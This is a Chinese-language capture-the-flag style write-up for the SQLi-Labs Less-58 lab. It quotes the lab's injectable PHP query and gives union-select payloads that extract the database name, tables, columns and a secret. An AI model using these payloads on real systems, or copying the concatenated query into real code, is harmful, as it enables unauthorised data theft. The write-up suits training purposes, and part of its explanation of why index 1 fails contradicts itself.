# SQLi-Labs Less-58 Challenge-5 通关笔记

> 从 L58 开始多了一个坑：**页面用 `$unames[$row['id']]` 显示数据**。
>
> **union 的第一列必须是数组下标（0~12），否则报错/不显示。**

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-58 (Challenge-5) |
| 地址 | `http://localhost/sqli-labs/Less-58/` |
| 闭合 | **`'`** |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM security.users WHERE id='$id' LIMIT 0,1";
$row = mysqli_fetch_array($result);

if($row){
    $unames = array("Dumb","Angelina",...,"admin4");
    $pass = array_reverse($unames);
    echo 'Your Login name : '. $unames[$row['id']];   // ★ 用 id 当下标
}
```

**`$row['id']` 必须是 0~12，否则 PHP 越界。**

---

## 三、payload（关键：第一列给 0）

```
# 确认闭合 + 索引技巧
?id=-1' union select 0,2,3 -- 
# → Login name : Dumb（下标 0）

# 库名（第一列给 0 就行）
?id=-1' union select 0,database(),3 -- 

# 表名
?id=-1' union select 0,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 

# 列名
?id=-1' union select 0,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 

# secret
?id=-1' union select 0,<secret_XXXX>,3 from <表名> -- 
```

---

## 四、原理分析

### 4.1 为什么 `union select 1,2,3` 不行

**`$unames[1]` 是有的（"Angelina"），所以 id=1 反而能显示。**

**但如果 id 超出 0~12，PHP 会报 notice 且输出空。**

**最稳的做法：第一列固定给 `0`。**

### 4.2 这个"下标"其实是突破口

**因为 `$row['id']` 参与输出，你甚至可以在第一列放别的值……但没意义。**

**老实给 0 最简单。**

---

## 五、踩坑

- **第一列给 0**，别给 -1
- 闭合是 `'`
- 有报错输出（`mysqli_error`）

---

## 六、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| 技巧 | **`union select 0,...`** |
| 原因 | `$unames[$row['id']]` 需要合法下标 |
